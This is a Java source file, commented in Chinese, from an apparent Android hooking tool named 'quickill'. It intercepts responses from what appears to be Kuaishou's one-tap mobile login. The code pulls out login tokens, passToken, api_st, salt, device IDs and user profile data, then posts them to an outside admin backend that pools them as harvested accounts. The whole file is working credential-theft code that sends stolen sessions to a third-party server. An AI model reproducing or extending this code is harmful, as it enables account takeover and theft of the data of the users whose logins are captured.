package com.yarrd.quickill;

import org.json.JSONObject;

/**
 * 登录态流转：抓到的响应 → 组装成后台要的字段 → 回传
 *
 * 后台接口（likeadmin 8784）
 *   POST /api/preauth/ingest/account
 *     {token, salt, did, egid, apist, passtoken, uid, user_name, headurl, carrier}
 *   POST /api/preauth/ingest/job
 *     {job_id, carrier, mode, state, fake_mobile, uid, error}
 *
 * 关心两类响应：
 *   mobileQuick          换票结果（711 多账号 / 1 单账号 / 220003 失败）
 *   user/login/token     最终登录态（含 token / api_st / passToken / salt）
 */
public final class Flow {

    private Flow() {
    }

    public static void onResp(String url, int code, String body) {
        if (url == null || body == null) return;
        if (url.contains("mobileQuick")) {
            onQuick(body);
        } else if (url.contains("user/login/token")) {
            onLogin(body);
        }
    }

    /** 换票结果 */
    private static void onQuick(String body) {
        try {
            JSONObject j = new JSONObject(body);
            int result = j.optInt("result", -1);
            JSONObject p = new JSONObject();
            p.put("carrier", Cap.LAST_CARRIER);
            p.put("mode", "mobileQuick");
            p.put("state", result == 1 || result == 711 ? "quick_ok" : "quick_fail");
            p.put("error", result == 1 || result == 711 ? "" : j.optString("error_msg"));
            Post.job(p);
            Cap.w("[FLOW] mobileQuick result=" + result);
        } catch (Throwable t) {
            Cap.w("[FLOW] onQuick: " + t);
        }
    }

    /** 最终登录态 → 账号库 */
    private static void onLogin(String body) {
        try {
            JSONObject j = new JSONObject(body);
            if (j.optInt("result", -1) != 1) {
                Cap.w("[FLOW] login/token 未成功: " + j.optInt("result", -1));
                return;
            }
            JSONObject user = j.optJSONObject("user");
            JSONObject region = j.optJSONObject("region");

            JSONObject p = new JSONObject();
            p.put("token", str(j, "token"));
            p.put("salt", str(j, "token_client_salt"));
            p.put("did", Cap.DID);
            p.put("egid", Cap.EGID);
            p.put("apist", str(j, "kuaishou.api_st"));
            p.put("passtoken", str(j, "passToken"));
            p.put("uid", user == null ? "" : user.optString("user_id"));
            p.put("user_name", user == null ? "" : user.optString("user_name"));
            p.put("headurl", user == null ? "" : user.optString("headurl"));
            p.put("carrier", Cap.LAST_CARRIER);
            p.put("region", region == null ? "" : region.optString("name"));
            p.put("expire_time", j.optLong("quickloginTokenExpireTime", 0L));

            if (p.optString("uid").isEmpty()) {
                Cap.w("[FLOW] login/token 里没有 user_id，跳过");
                return;
            }
            Cap.w("[FLOW] 入池 uid=" + p.optString("uid")
                    + " carrier=" + p.optString("carrier")
                    + " token=" + shorten(p.optString("token")));
            Post.account(p);
        } catch (Throwable t) {
            Cap.w("[FLOW] onLogin: " + t);
        }
    }

    private static String str(JSONObject j, String key) {
        String v = j.optString(key, "");
        return v == null ? "" : v;
    }

    private static String shorten(String s) {
        if (s == null) return "";
        return s.length() <= 16 ? s : s.substring(0, 16) + "…";
    }
}